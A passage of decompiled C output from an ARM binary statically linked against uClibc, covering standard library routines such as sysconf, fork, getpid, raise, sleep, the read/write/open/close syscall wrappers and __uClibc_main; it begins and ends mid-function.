           ((*(ushort *)((uint)(byte)pdVar5->d_name[3] * 2 + *(int *)(iVar7 + iVar4)) & 8) != 0)) {
          iVar8 = iVar8 + 1;
        }
      }
      closedir(__dirp);
    }
    if (iVar8 == 0) {
      return 1;
    }
    return iVar8;
  case 0x54:
    lVar6 = nprocessors_onln();
    return lVar6;
  case 0x55:
    return -1;
  case 0x56:
    return -1;
  case 0x57:
    return 0x7fffffff;
  case 0x58:
    return 0x1000;
  case 0x59:
    return 500;
  case 0x5a:
    return 4;
  case 0x5b:
    return 1;
  case 0x5c:
    return 1;
  case 0x5d:
    return 1;
  case 0x5e:
    return 1;
  case 0x5f:
    return DAT_0001e8d0;
  case 0x60:
    return -1;
  case 0x61:
    return -1;
  case 0x62:
    return 1;
  case 99:
    return 1;
  case 100:
    return 1;
  case 0x65:
    return 8;
  case 0x66:
    return 0xff;
  case 0x67:
    return 0;
  case 0x68:
    return 0x7fffffff;
  case 0x69:
    return -0x80000000;
  case 0x6a:
    return 0x20;
  case 0x6b:
    return 0x20;
  case 0x6c:
    return 0x10;
  case 0x6d:
    return 0x14;
  case 0x6e:
    return DAT_0001e8f0;
  case 0x6f:
    return 0x7f;
  case 0x70:
    return -0x80;
  case 0x71:
    return DAT_0001e8f0;
  case 0x72:
    return DAT_0001e8e4;
  case 0x73:
    return 0xff;
  case 0x74:
    return -1;
  case 0x75:
    return -1;
  case 0x76:
    return DAT_0001e8e8;
  case 0x77:
    return 9;
  case 0x78:
    return 0x800;
  case 0x79:
    return 0x7fffffff;
  case 0x7a:
    return 0x7fffffff;
  case 0x7b:
    return 0x7fffffff;
  case 0x7c:
    return 0x7fffffff;
  case 0x7d:
    return 1;
  case 0x7e:
    return 1;
  case 0x7f:
    return -1;
  case 0x80:
    return -1;
  case 0x81:
    return 1;
  case 0x82:
    return 1;
  case 0x83:
    return 1;
  case 0x84:
    break;
  case 0x85:
    break;
  case 0x86:
    break;
  case 0x87:
    break;
  case 0x88:
    break;
  case 0x89:
    break;
  case 0x8a:
    break;
  case 0x8b:
    return -1;
  case 0x8c:
    break;
  case 0x8d:
    break;
  case 0x8e:
    break;
  case 0x8f:
    break;
  case 0x90:
    break;
  case 0x91:
    break;
  case 0x92:
    break;
  case 0x93:
    break;
  case 0x94:
    break;
  case 0x95:
    software_interrupt(0);
    return DAT_0001e8ec;
  case 0x96:
    break;
  case 0x97:
    break;
  case 0x98:
    break;
  case 0x99:
    break;
  case 0x9a:
    break;
  case 0x9b:
    break;
  case 0x9c:
    break;
  case 0x9d:
    break;
  case 0x9e:
    break;
  case 0x9f:
    break;
  case 0xa0:
    break;
  case 0xa1:
    break;
  case 0xa2:
    break;
  case 0xa3:
    break;
  case 0xa4:
    break;
  case 0xa5:
    break;
  case 0xa6:
    break;
  case 0xa7:
    break;
  case 0xa8:
    break;
  case 0xa9:
    break;
  case 0xaa:
    break;
  case 0xab:
    break;
  case 0xac:
    break;
  case 0xad:
    break;
  case 0xae:
    break;
  case 0xaf:
    break;
  case 0xb0:
    break;
  case 0xb1:
    break;
  case 0xb2:
    break;
  case 0xb3:
    break;
  case 0xb4:
    break;
  case 0xb5:
    break;
  case 0xb6:
    break;
  case 0xb7:
    break;
  case 0xb8:
    break;
  case 0xb9:
    break;
  case 0xba:
    break;
  case 0xbb:
    break;
  case 0xbc:
    break;
  case 0xbd:
    break;
  case 0xbe:
    break;
  case 0xbf:
    break;
  case 0xc0:
    break;
  case 0xc1:
    break;
  case 0xc2:
    break;
  case 0xc3:
    break;
  case 0xc4:
    break;
  case 0xc5:
    break;
  case 0xc6:
    break;
  case 199:
    break;
  case 200:
    break;
  case 0xc9:
    break;
  case 0xca:
    break;
  case 0xcb:
    break;
  case 0xcc:
    break;
  case 0xcd:
    break;
  case 0xce:
    break;
  case 0xcf:
    break;
  case 0xd0:
    break;
  case 0xd1:
    break;
  case 0xd2:
    break;
  case 0xd3:
    break;
  case 0xd4:
    break;
  case 0xd5:
    break;
  case 0xd6:
    break;
  case 0xd7:
    break;
  case 0xd8:
    break;
  case 0xd9:
    break;
  case 0xda:
    break;
  case 0xdb:
    break;
  case 0xdc:
    break;
  case 0xdd:
    break;
  case 0xde:
    break;
  case 0xdf:
    break;
  case 0xe0:
    break;
  case 0xe1:
    break;
  case 0xe2:
    break;
  case 0xe3:
    break;
  case 0xe4:
    break;
  case 0xe5:
    break;
  case 0xe6:
    break;
  case 0xe7:
    break;
  case 0xe8:
    break;
  case 0xe9:
    break;
  case 0xea:
    break;
  case 0xeb:
    break;
  case 0xec:
    break;
  case 0xed:
    return 1;
  case 0xee:
    return 1;
  case 0xef:
    return -1;
  case 0xf0:
    return -1;
  }
  iVar7 = __aeabi_read_tp(__name,in_r1,DAT_0001e8cc);
  *(undefined4 *)(iVar7 + *(int *)(extraout_r2 + 0x1e6d0)) = 0x16;
  return -1;
}

// ---- fork @ 0001e8f4 ----
__pid_t fork(void)

{
  int iVar1;
  int iVar2;
  uint *puVar3;
  uint *puVar4;
  undefined4 uVar5;
  undefined4 extraout_r1;
  uint *extraout_r2;
  uint *extraout_r2_00;
  int *piVar6;
  int *extraout_r2_01;
  int extraout_r2_02;
  uint *extraout_r2_03;
  uint *extraout_r2_04;
  uint uVar7;
  int iVar8;
  int extraout_r3;
  uint uVar9;
  uint uVar10;
  undefined1 *puVar11;
  undefined4 *puVar12;
  int *piVar13;
  int *piVar14;
  int iVar15;
  undefined4 *puVar16;
  undefined1 *puVar17;
  bool bVar19;
  undefined8 uVar20;
  ulonglong uVar21;
  int local_58 [5];
  undefined4 uStack_44;
  undefined4 uStack_40;
  undefined4 local_3c;
  undefined4 uStack_38;
  undefined4 uStack_34;
  undefined1 *puVar18;
  
  iVar2 = DAT_0001ec9c;
  iVar15 = DAT_0001ec98 + 0x1e914;
  do {
    do {
      piVar14 = *(int **)(iVar15 + iVar2);
      if (piVar14 == (int *)0x0) {
        piVar13 = (int *)0x0;
        goto LAB_0001e9f4;
      }
      uVar5 = (*(code *)&SUB_ffff0fa0)();
      uVar7 = piVar14[5];
      uVar20 = CONCAT44(uVar7 + 1,uVar5);
    } while (uVar7 == 0);
    puVar3 = (uint *)(*(int *)(iVar15 + iVar2) + 0x14);
    do {
      uVar9 = *puVar3;
      bVar19 = uVar7 <= uVar9;
      if (uVar9 != uVar7) break;
      uVar20 = (*(code *)&SUB_ffff0fc0)(uVar7,(int)((ulonglong)uVar20 >> 0x20));
      puVar3 = extraout_r2;
      uVar9 = uVar7;
    } while (!bVar19);
  } while (uVar9 != uVar7);
  puVar11 = (undefined1 *)0x0;
  piVar6 = local_58 + 4;
  while( true ) {
    uVar5 = (undefined4)uVar20;
    if ((code *)piVar14[1] != (code *)0x0) {
      uVar5 = (*(code *)piVar14[1])(uVar5,(int)((ulonglong)uVar20 >> 0x20));
    }
    puVar17 = (undefined1 *)((int)piVar6 + -0x10);
    puVar18 = (undefined1 *)((int)piVar6 + -0x10);
    piVar13 = (int *)((int)piVar6 + -0x10);
    *(int **)((int)piVar6 + -0x10) = piVar14;
    piVar14 = (int *)*piVar14;
    *(undefined1 **)((int)piVar6 + -0xc) = puVar11;
    if (piVar14 == (int *)0x0) break;
    do {
      uVar7 = piVar14[5];
      uVar20 = CONCAT44(uVar7 + 1,uVar5);
      puVar3 = (uint *)(piVar14 + 5);
      do {
        uVar9 = *puVar3;
        bVar19 = uVar7 <= uVar9;
        if (uVar9 != uVar7) break;
        uVar20 = (*(code *)&SUB_ffff0fc0)(uVar7);
        puVar3 = extraout_r2_00;
        uVar9 = uVar7;
      } while (!bVar19);
      uVar5 = (undefined4)uVar20;
      puVar11 = puVar18;
      piVar6 = (int *)puVar17;
    } while (uVar9 != uVar7);
  }
LAB_0001e9f4:
  piVar14 = *(int **)(iVar15 + DAT_0001eca0);
  iVar2 = __aeabi_read_tp();
  if (piVar14[2] != iVar2 + -0x490) {
    uVar5 = 1;
    piVar6 = piVar14;
    do {
      iVar8 = *piVar6;
      bVar19 = true;
      if (iVar8 != 0) goto LAB_0001ea40;
      (*(code *)&SUB_ffff0fc0)(0,uVar5);
      uVar5 = extraout_r1;
      piVar6 = extraout_r2_01;
    } while (!bVar19);
    iVar8 = 0;
LAB_0001ea40:
    if (iVar8 != 0) {
      __lll_lock_wait_private(piVar14);
    }
    piVar14[2] = iVar2 + -0x490;
  }
  *(int *)(*(int *)(iVar15 + DAT_0001eca0) + 4) = *(int *)(*(int *)(iVar15 + DAT_0001eca0) + 4) + 1;
  iVar8 = *(int *)(iVar2 + -0x424);
  uVar5 = 0;
  *(int *)(iVar2 + -0x424) = -iVar8;
  software_interrupt(0);
  if (DAT_0001eca4 < 0xfffff001) {
    uVar7 = DAT_0001eca4;
    if (DAT_0001eca4 == 0) {
      piVar14 = *(int **)(iVar15 + DAT_0001ecac);
      if (piVar14 != (int *)0x0) {
        *piVar14 = *piVar14 + 4;
      }
      iVar8 = **(int **)(iVar15 + DAT_0001ecb0);
      puVar12 = (undefined4 *)(iVar15 + DAT_0001ecb4);
      *(undefined4 *)(iVar2 + -0x424) = *(undefined4 *)(iVar2 + -0x428);
      for (; iVar8 != 0; iVar8 = *(int *)(iVar8 + 0x20)) {
        uStack_44 = puVar12[1];
        uStack_40 = puVar12[2];
        local_58[4] = *puVar12;
        *(undefined4 *)(iVar8 + 0x38) = *puVar12;
        *(undefined4 *)(iVar8 + 0x3c) = uStack_44;
        *(undefined4 *)(iVar8 + 0x40) = uStack_40;
      }
      puVar12 = (undefined4 *)(iVar15 + DAT_0001ecb8);
      uStack_38 = puVar12[1];
      uStack_34 = puVar12[2];
      local_3c = *puVar12;
      puVar16 = *(undefined4 **)(iVar15 + DAT_0001eca0);
      *puVar16 = *puVar12;
      puVar16[1] = uStack_38;
      puVar16[2] = uStack_34;
      while (piVar13 != (int *)0x0) {
        if (*(code **)(*piVar13 + 0xc) != (code *)0x0) {
          (**(code **)(*piVar13 + 0xc))();
        }
        iVar2 = *piVar13;
        piVar13 = (int *)piVar13[1];
        *(undefined4 *)(iVar2 + 0x14) = 1;
      }
      *(undefined4 *)(iVar15 + DAT_0001ecbc) = 0;
      return 0;
    }
  }
  else {
    uVar20 = __aeabi_read_tp(DAT_0001eca4,0,DAT_0001eca4,DAT_0001eca8);
    uVar5 = (undefined4)((ulonglong)uVar20 >> 0x20);
    *(int *)((int)uVar20 + *(int *)(extraout_r3 + 0x1eaa8)) = -extraout_r2_02;
    uVar7 = 0xffffffff;
  }
  iVar1 = DAT_0001eca0;
  *(int *)(iVar2 + -0x424) = iVar8;
  puVar3 = *(uint **)(iVar15 + iVar1);
  uVar21 = CONCAT44(uVar5,puVar3);
  uVar9 = puVar3[1];
  puVar3[1] = uVar9 - 1;
  if (uVar9 - 1 == 0) {
    puVar3[2] = 0;
    puVar4 = puVar3;
    do {
      uVar9 = *puVar3;
      uVar21 = ZEXT48(puVar4);
      puVar4 = puVar3;
      do {
        uVar10 = *puVar4;
        bVar19 = uVar9 <= uVar10;
        if (uVar10 != uVar9) break;
        uVar21 = (*(code *)&SUB_ffff0fc0)(uVar9,(int)(uVar21 >> 0x20));
        puVar4 = extraout_r2_03;
        uVar10 = uVar9;
      } while (!bVar19);
      puVar4 = (uint *)uVar21;
    } while (uVar10 != uVar9);
    if (1 < (int)uVar10) {
      uVar21 = CONCAT44((int)(uVar21 >> 0x20) + 0x81,puVar3);
      software_interrupt(0);
    }
  }
  do {
    uVar5 = (undefined4)uVar21;
    if (piVar13 == (int *)0x0) {
      return uVar7;
    }
    if (*(code **)(*piVar13 + 8) != (code *)0x0) {
      uVar5 = (**(code **)(*piVar13 + 8))(uVar5,(int)(uVar21 >> 0x20));
    }
    iVar2 = *piVar13;
    do {
      uVar9 = *(uint *)(iVar2 + 0x14);
      uVar21 = CONCAT44(uVar9 - 1,uVar5);
      puVar3 = (uint *)(iVar2 + 0x14);
      do {
        uVar10 = *puVar3;
        bVar19 = uVar9 <= uVar10;
        if (uVar10 != uVar9) break;
        uVar21 = (*(code *)&SUB_ffff0fc0)(uVar9);
        puVar3 = extraout_r2_04;
        uVar10 = uVar9;
      } while (!bVar19);
      uVar5 = (undefined4)uVar21;
    } while (uVar10 != uVar9);
    if (uVar10 == 1) {
      iVar2 = *piVar13;
      uVar21 = CONCAT44(iVar2,uVar5);
      if (*(int *)(iVar2 + 0x18) != 0) {
        uVar21 = CONCAT44(0x81,*(undefined4 *)(iVar2 + 0x14));
        software_interrupt(0);
      }
    }
    piVar13 = (int *)piVar13[1];
  } while( true );
}

// ---- __lll_lock_wait_private @ 0001ecc0 ----

int * __lll_lock_wait_private(int *param_1)

{
  int *piVar1;
  int *piVar2;
  int *extraout_r2;
  int *extraout_r2_00;
  int iVar3;
  bool bVar4;
  undefined8 uVar5;
  
  piVar2 = param_1;
  do {
    uVar5 = CONCAT44(2,piVar2);
    piVar2 = param_1;
    do {
      piVar1 = (int *)uVar5;
      iVar3 = *piVar2;
      bVar4 = iVar3 != 0;
      if (iVar3 != 1) goto LAB_0001ecf8;
      uVar5 = (*(code *)&SUB_ffff0fc0)(1,(int)((ulonglong)uVar5 >> 0x20));
      piVar1 = (int *)uVar5;
      piVar2 = extraout_r2;
    } while (!bVar4);
    iVar3 = 1;
LAB_0001ecf8:
    if (iVar3 != 0) {
      software_interrupt(0);
      piVar1 = param_1;
    }
    uVar5 = CONCAT44(2,piVar1);
    piVar1 = param_1;
    do {
      piVar2 = (int *)uVar5;
      iVar3 = *piVar1;
      bVar4 = true;
      if (iVar3 != 0) goto LAB_0001ed48;
      uVar5 = (*(code *)&SUB_ffff0fc0)(0,(int)((ulonglong)uVar5 >> 0x20));
      piVar2 = (int *)uVar5;
      piVar1 = extraout_r2_00;
    } while (!bVar4);
    iVar3 = 0;
LAB_0001ed48:
    if (iVar3 == 0) {
      return piVar2;
    }
  } while( true );
}

// ---- getpid @ 0001ed58 ----
__pid_t getpid(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  
  iVar1 = __aeabi_read_tp();
  iVar3 = *(int *)(iVar1 + -0x424);
  iVar2 = iVar3;
  if ((iVar3 < 1) &&
     (((iVar2 = iVar1, iVar3 != 0 || (iVar2 = *(int *)(iVar1 + -0x428), iVar2 == 0)) &&
      (software_interrupt(0), iVar3 == 0)))) {
    *(int *)(iVar1 + -0x428) = iVar2;
  }
  return iVar2;
}

// ---- raise @ 0001eda0 ----

int raise(int __sig)

{
  int iVar1;
  uint uVar2;
  uint uVar3;
  int extraout_r2;
  uint uVar4;
  int extraout_r3;
  int extraout_r3_00;
  uint uVar5;
  uint uVar6;
  undefined8 uVar7;
  
  iVar1 = __aeabi_read_tp();
  uVar5 = *(uint *)(iVar1 + -0x428);
  uVar2 = *(uint *)(iVar1 + -0x424);
  uVar3 = uVar2;
  if (uVar5 == 0) {
    software_interrupt(0);
    *(uint *)(iVar1 + -0x428) = uVar2;
    uVar5 = uVar2;
  }
  else if (((int)uVar2 < 1) && (uVar3 = uVar5, (uVar2 & 0x7fffffff) != 0)) {
    uVar3 = -uVar2;
  }
  software_interrupt(0);
  uVar2 = uVar5;
  uVar4 = uVar3;
  if (0xfffff000 < uVar3) {
    uVar7 = __aeabi_read_tp(uVar3,uVar5,uVar3,DAT_0001ee84);
    *(int *)((int)uVar7 + *(int *)(extraout_r3 + 0x1ee1c)) = -extraout_r2;
    uVar3 = 0xffffffff;
    uVar2 = (uint)((ulonglong)uVar7 >> 0x20);
    uVar4 = -extraout_r2;
  }
  uVar6 = uVar3;
  if (((uVar3 == 0xffffffff) &&
      (iVar1 = __aeabi_read_tp(0xffffffff,uVar2,uVar4,DAT_0001ee88),
      *(int *)(iVar1 + *(int *)(extraout_r3_00 + 0x1ee40)) == 0x26)) &&
     (software_interrupt(0), uVar6 = uVar5, 0xfffff000 < uVar5)) {
    *(uint *)(iVar1 + *(int *)(DAT_0001ee8c + 0x1ee70)) = -uVar5;
    uVar6 = uVar3;
  }
  return uVar6;
}

// ---- sleep @ 0001ee90 ----

uint sleep(uint __seconds)

{
  int iVar1;
  uint uVar2;
  uint extraout_r1;
  uint *puVar3;
  uint *extraout_r2;
  sigaction *psVar4;
  sigaction *__act;
  int iVar5;
  bool bVar6;
  _union_1051 local_3c [5];
  uint local_28;
  sigaction *local_24;
  timespec local_20;
  
  __act = (sigaction *)0x0;
  iVar5 = DAT_0001efb0 + 0x1eeac;
  local_20.tv_nsec = 0;
  local_20.tv_sec = __seconds;
  if (__seconds == 0) {
    iVar1 = __aeabi_read_tp();
    if ((*(uint *)(iVar1 + -0x40c) & 0xffffffb9) != 8) {
      return 0;
    }
    *(undefined4 *)(iVar1 + -0x270) = 0xffffffff;
    do {
      __act = *(sigaction **)(iVar1 + -0x40c);
      uVar2 = (uint)__act | 0x10;
      puVar3 = (uint *)(iVar1 + -0x40c);
      do {
        psVar4 = (sigaction *)*puVar3;
        bVar6 = __act <= psVar4;
        if (psVar4 != __act) break;
        (*(code *)&SUB_ffff0fc0)(__act,uVar2);
        uVar2 = extraout_r1;
        puVar3 = extraout_r2;
        psVar4 = __act;
      } while (!bVar6);
    } while (psVar4 != __act);
    (**(code **)(iVar5 + DAT_0001efb4))(*(undefined4 *)(iVar1 + -0x410));
  }
  local_28 = 0x10000;
  local_24 = __act;
  sigaction(0x11,__act,(sigaction *)local_3c);
  if (local_3c[0].sa_handler == (__sighandler_t)0x1) {
    sigprocmask((int)__act,(sigset_t *)&local_28,(sigset_t *)&local_28);
  }
  iVar5 = nanosleep(&local_20,&local_20);
  if (iVar5 == 0) {
    uVar2 = 0;
  }
  else {
    uVar2 = local_20.tv_sec;
    if (DAT_0001efb8 < local_20.tv_nsec) {
      uVar2 = local_20.tv_sec + 1;
    }
  }
  if ((local_28 & 0x10000) == 0) {
    sigprocmask(2,(sigset_t *)&local_28,(sigset_t *)0x0);
  }
  return uVar2;
}

// ---- __close_nocancel @ 0001efc4 ----

void __close_nocancel(void)

{
  bool in_CY;
  
  software_interrupt(0);
  if (!in_CY) {
    return;
  }
  __syscall_error();
  return;
}

// ---- close @ 0001efe0 ----

int close(int __fd)

{
  int iVar1;
  undefined4 uVar2;
  
  if (*(int *)(DAT_0001efc0 + 0x1efec) != 0) {
    uVar2 = __libc_enable_asynccancel();
    software_interrupt(0);
    __libc_disable_asynccancel(uVar2);
    if ((uint)__fd < 0xfffff000) {
      return __fd;
    }
    iVar1 = __syscall_error();
    return iVar1;
  }
  software_interrupt(0);
  if ((uint)__fd < 0xfffff000) {
    return __fd;
  }
  iVar1 = __syscall_error();
  return iVar1;
}

// ---- __open_nocancel @ 0001f054 ----

void __open_nocancel(void)

{
  bool in_CY;
  
  software_interrupt(0);
  if (!in_CY) {
    return;
  }
  __syscall_error();
  return;
}

// ---- open @ 0001f070 ----

int open(char *__file,int __oflag,...)

{
  int iVar1;
  undefined4 uVar2;
  undefined4 in_r2;
  undefined4 in_r3;
  
  if (*(int *)(DAT_0001f050 + 0x1f07c) != 0) {
    uVar2 = __libc_enable_asynccancel();
    software_interrupt(0);
    __libc_disable_asynccancel(uVar2,__oflag,in_r2,in_r3);
    if (__file < (char *)0xfffff000) {
      return (int)__file;
    }
    iVar1 = __syscall_error();
    return iVar1;
  }
  software_interrupt(0);
  if (__file < (char *)0xfffff000) {
    return (int)__file;
  }
  iVar1 = __syscall_error();
  return iVar1;
}

// ---- __write_nocancel @ 0001f0e4 ----

void __write_nocancel(void)

{
  bool in_CY;
  
  software_interrupt(0);
  if (!in_CY) {
    return;
  }
  __syscall_error();
  return;
}

// ---- write @ 0001f100 ----

ssize_t write(int __fd,void *__buf,size_t __n)

{
  ssize_t sVar1;
  undefined4 uVar2;
  undefined4 in_r3;
  
  if (*(int *)(DAT_0001f0e0 + 0x1f10c) != 0) {
    uVar2 = __libc_enable_asynccancel();
    software_interrupt(0);
    __libc_disable_asynccancel(uVar2,__buf,__n,in_r3);
    if ((uint)__fd < 0xfffff000) {
      return __fd;
    }
    sVar1 = __syscall_error();
    return sVar1;
  }
  software_interrupt(0);
  if ((uint)__fd < 0xfffff000) {
    return __fd;
  }
  sVar1 = __syscall_error();
  return sVar1;
}

// ---- __GI___read_nocancel @ 0001f174 ----

void __GI___read_nocancel(void)

{
  bool in_CY;
  
  software_interrupt(0);
  if (!in_CY) {
    return;
  }
  __syscall_error();
  return;
}

// ---- read @ 0001f190 ----

ssize_t read(int __fd,void *__buf,size_t __nbytes)

{
  ssize_t sVar1;
  undefined4 uVar2;
  undefined4 in_r3;
  
  if (*(int *)(DAT_0001f170 + 0x1f19c) != 0) {
    uVar2 = __libc_enable_asynccancel();
    software_interrupt(0);
    __libc_disable_asynccancel(uVar2,__buf,__nbytes,in_r3);
    if ((uint)__fd < 0xfffff000) {
      return __fd;
    }
    sVar1 = __syscall_error();
    return sVar1;
  }
  software_interrupt(0);
  if ((uint)__fd < 0xfffff000) {
    return __fd;
  }
  sVar1 = __syscall_error();
  return sVar1;
}

// ---- __libc_disable_asynccancel @ 0001f200 ----

uint __libc_disable_asynccancel(uint param_1)

{
  uint uVar1;
  uint *puVar2;
  uint *extraout_r2;
  uint uVar3;
  uint uVar4;
  uint uVar5;
  bool bVar6;
  ulonglong uVar7;
  
  if ((param_1 & 2) == 0) {
    uVar1 = __aeabi_read_tp();
    param_1 = uVar1;
    uVar3 = *(uint *)(uVar1 - 0x40c);
    do {
      uVar5 = uVar3 & 0xfffffffd;
      uVar7 = CONCAT44(uVar3,param_1) & 0xfffffffdffffffff;
      puVar2 = (uint *)(uVar1 - 0x40c);
      do {
        param_1 = (uint)uVar7;
        uVar4 = *puVar2;
        bVar6 = uVar3 <= uVar4;
        if (uVar4 != uVar3) break;
        uVar7 = (*(code *)&SUB_ffff0fc0)(uVar3,(int)(uVar7 >> 0x20));
        param_1 = (uint)uVar7;
        puVar2 = extraout_r2;
        uVar4 = uVar3;
      } while (!bVar6);
      bVar6 = uVar4 != uVar3;
      uVar3 = uVar4;
    } while (bVar6);
    while ((uVar5 & 0xc) == 4) {
      param_1 = uVar1 - 0x40c;
      software_interrupt(0);
      uVar5 = *(uint *)(uVar1 - 0x40c);
    }
  }
  return param_1;
}

// ---- __libc_enable_asynccancel @ 0001f288 ----

uint __libc_enable_asynccancel(void)

{
  int iVar1;
  int iVar2;
  uint extraout_r1;
  uint extraout_r1_00;
  uint *puVar3;
  uint *extraout_r2;
  uint *puVar4;
  uint *extraout_r2_00;
  uint uVar5;
  uint uVar6;
  uint uVar7;
  uint uVar8;
  bool bVar9;
  
  iVar1 = DAT_0001f35c;
  iVar2 = __aeabi_read_tp();
  uVar5 = *(uint *)(iVar2 + -0x40c);
  do {
    uVar8 = uVar5;
    uVar7 = uVar8 | 2;
    if (uVar7 == uVar8) {
      return uVar8;
    }
    puVar3 = (uint *)(iVar2 + -0x40c);
    do {
      uVar5 = *puVar3;
      bVar9 = uVar8 <= uVar5;
      if (uVar5 != uVar8) break;
      (*(code *)&SUB_ffff0fc0)(uVar8,uVar7);
      uVar7 = extraout_r1;
      puVar3 = extraout_r2;
      uVar5 = uVar8;
    } while (!bVar9);
  } while (uVar5 != uVar8);
  if ((uVar8 & 0xffffffbb | 2) == 10) {
    *(undefined4 *)(iVar2 + -0x270) = 0xffffffff;
    do {
      uVar7 = *(uint *)(iVar2 + -0x40c);
      uVar5 = uVar7 | 0x10;
      puVar4 = puVar3;
      do {
        uVar6 = *puVar4;
        bVar9 = uVar7 <= uVar6;
        if (uVar6 != uVar7) break;
        (*(code *)&SUB_ffff0fc0)(uVar7,uVar5);
        uVar5 = extraout_r1_00;
        puVar4 = extraout_r2_00;
        uVar6 = uVar7;
      } while (!bVar9);
    } while (uVar6 != uVar7);
    (**(code **)(iVar1 + 0x1f2a4 + DAT_0001f360))(*(undefined4 *)(iVar2 + -0x410));
  }
  return uVar8;
}

// ---- __pthread_mutex_trylock @ 0001f364 ----

undefined4 __pthread_mutex_trylock(void)

{
  return 0;
}

// ---- __pthread_mutex_init @ 0001f36c ----

undefined4 __pthread_mutex_init(void)

{
  return 0;
}

// ---- _pthread_cleanup_push_defer @ 0001f374 ----

void _pthread_cleanup_push_defer(undefined4 *param_1,undefined4 param_2,undefined4 param_3)

{
  *param_1 = param_2;
  param_1[1] = param_3;
  return;
}

// ---- _pthread_cleanup_pop_restore @ 0001f37c ----

void _pthread_cleanup_pop_restore(undefined4 *param_1,int param_2)

{
  if (param_2 != 0) {
    (*(code *)*param_1)(param_1[1]);
  }
  return;
}

// ---- __uClibc_fini @ 0001f3a8 ----

void __uClibc_fini(void)

{
  int iVar1;
  int iVar2;
  int iVar3;
  bool bVar4;
  
  iVar2 = DAT_0001f414 + 0x1f3c0;
  iVar1 = DAT_0001f418 - DAT_0001f410 >> 2;
  iVar3 = iVar2 + DAT_0001f410;
  while (bVar4 = iVar1 != 0, iVar1 = iVar1 + -1, bVar4) {
    (**(code **)(iVar3 + iVar1 * 4))();
  }
  if (*(code **)(iVar2 + DAT_0001f41c) != (code *)0x0) {
    (**(code **)(iVar2 + DAT_0001f41c))();
  }
  if (*(code **)(iVar2 + DAT_0001f420) != (code *)0x0) {
    (**(code **)(iVar2 + DAT_0001f420))();
  }
  return;
}

// ---- __check_one_fd @ 0001f424 ----

void __check_one_fd(int param_1,int param_2)

{
  int iVar1;
  
  iVar1 = fcntl(param_1,1);
  if ((iVar1 == -1) &&
     (iVar1 = open((char *)(DAT_0001f470 + 0x1f44c + DAT_0001f474),param_2), iVar1 != param_1)) {
    abort();
  }
  return;
}

// ---- __uClibc_init @ 0001f478 ----

void __uClibc_init(void)

{
  int *piVar1;
  code *pcVar2;
  int iVar3;
  
  iVar3 = DAT_0001f4c4 + 0x1f48c;
  piVar1 = *(int **)(iVar3 + DAT_0001f4c8);
  if (*piVar1 == 0) {
    *piVar1 = 0x1000;
    __pthread_initialize_minimal();
    pcVar2 = (code *)(iVar3 + DAT_0001f4cc);
    if (pcVar2 != (code *)0x0) {
      (*pcVar2)();
    }
  }
  return;
}

// ---- __uClibc_main @ 0001f4d0 ----
void __uClibc_main(code *param_1,int param_2,int *param_3,code *param_4,undefined4 param_5,
                  undefined4 param_6,undefined4 param_7)

{
  undefined4 uVar1;
  __uid_t _Var2;
  __uid_t _Var3;
  __gid_t _Var4;
  __gid_t _Var5;
  char *pcVar6;
  undefined4 *puVar7;
  int extraout_r1;
  int *piVar8;
  uint *puVar9;
  uint *extraout_r2;
  code *pcVar10;
  uint uVar11;
  char *pcVar12;
  uint uVar13;
  int iVar14;
  int *piVar15;
  int iVar16;
  int iVar17;
  uint *puVar18;
  bool bVar19;
  __jmp_buf_tag _Stack_190;
  undefined4 local_88;
  undefined4 local_84;
  undefined1 auStack_78 [52];
  int local_44;
  int local_1c;
  int local_14;
  int local_c;
  int local_4;
  
  iVar14 = DAT_0001f870 + 0x1f4f0;
  puVar7 = *(undefined4 **)(iVar14 + DAT_0001f874);
  piVar8 = param_3 + param_2 + 1;
  piVar15 = *(int **)(iVar14 + DAT_0001f878);
  bVar19 = piVar8 == (int *)*param_3;
  *piVar15 = (int)piVar8;
  if (bVar19) {
    piVar8 = param_3;
  }
  *puVar7 = param_7;
  pcVar10 = param_4;
  if (bVar19) {
    pcVar10 = (code *)(piVar8 + param_2);
  }
  *(undefined4 *)(iVar14 + DAT_0001f87c) = param_6;
  if (bVar19) {
    *piVar15 = (int)pcVar10;
  }
  memset(auStack_78,0,0x78);
  for (piVar15 = (int *)*piVar15; *piVar15 != 0; piVar15 = piVar15 + 1) {
  }
  for (puVar18 = (uint *)(piVar15 + 1); uVar11 = *puVar18, uVar11 != 0; puVar18 = puVar18 + 2) {
    if (uVar11 < 0xf) {
      memcpy(auStack_78 + uVar11 * 8,puVar18,8);
    }
  }
  _dl_aux_init(auStack_78);
  __uClibc_init();
  if (local_44 == 0) {
    local_44 = 0x1000;
  }
  **(int **)(iVar14 + DAT_0001f880) = local_44;
  if (local_1c == -1) {
    _Var2 = getuid();
    _Var3 = geteuid();
    if (_Var2 == _Var3) {
      _Var4 = getgid();
      _Var5 = getegid();
      if (_Var4 == _Var5) goto LAB_0001f5f0;
    }
  }
  else {
LAB_0001f5f0:
    if ((local_1c == -1) || ((local_1c == local_14 && (local_c == local_4)))) goto LAB_0001f640;
  }
  uVar1 = DAT_0001f884;
  __check_one_fd(0,0x8000);
  __check_one_fd(1,uVar1);
  __check_one_fd(2,uVar1);
LAB_0001f640:
  *(int *)(iVar14 + DAT_0001f888) = *param_3;
  iVar16 = *param_3;
  if (iVar16 != 0) {
    **(int **)(iVar14 + DAT_0001f88c) = iVar16;
    pcVar6 = rindex((char *)*param_3,0x2f);
    piVar8 = *(int **)(DAT_0001f890 + iVar14);
    pcVar12 = DAT_0001f890;
    if (pcVar6 != (char *)0x0) {
      pcVar12 = pcVar6 + 1;
    }
    *piVar8 = (int)pcVar6;
    if (pcVar6 != (char *)0x0) {
      *piVar8 = (int)pcVar12;
    }
    else {
      *piVar8 = iVar16;
    }
  }
  iVar16 = DAT_0001f898 - DAT_0001f894;
  iVar17 = iVar14 + DAT_0001f894;
  *(undefined4 *)(iVar14 + DAT_0001f89c) = param_5;
  for (uVar11 = 0; uVar11 < (uint)(iVar16 >> 2); uVar11 = uVar11 + 1) {
    (**(code **)(iVar17 + uVar11 * 4))();
  }
  if (param_4 != (code *)0x0) {
    (*param_4)();
  }
  iVar16 = DAT_0001f8a4 - DAT_0001f8a0;
  iVar17 = iVar14 + DAT_0001f8a0;
  for (uVar11 = 0; uVar11 < (uint)(iVar16 >> 2); uVar11 = uVar11 + 1) {
    (**(code **)(iVar17 + uVar11 * 4))();
  }
  if ((code *)(iVar14 + DAT_0001f8a8) != (code *)0x0) {
    puVar7 = (undefined4 *)(*(code *)(iVar14 + DAT_0001f8a8))();
    *puVar7 = 0;
  }
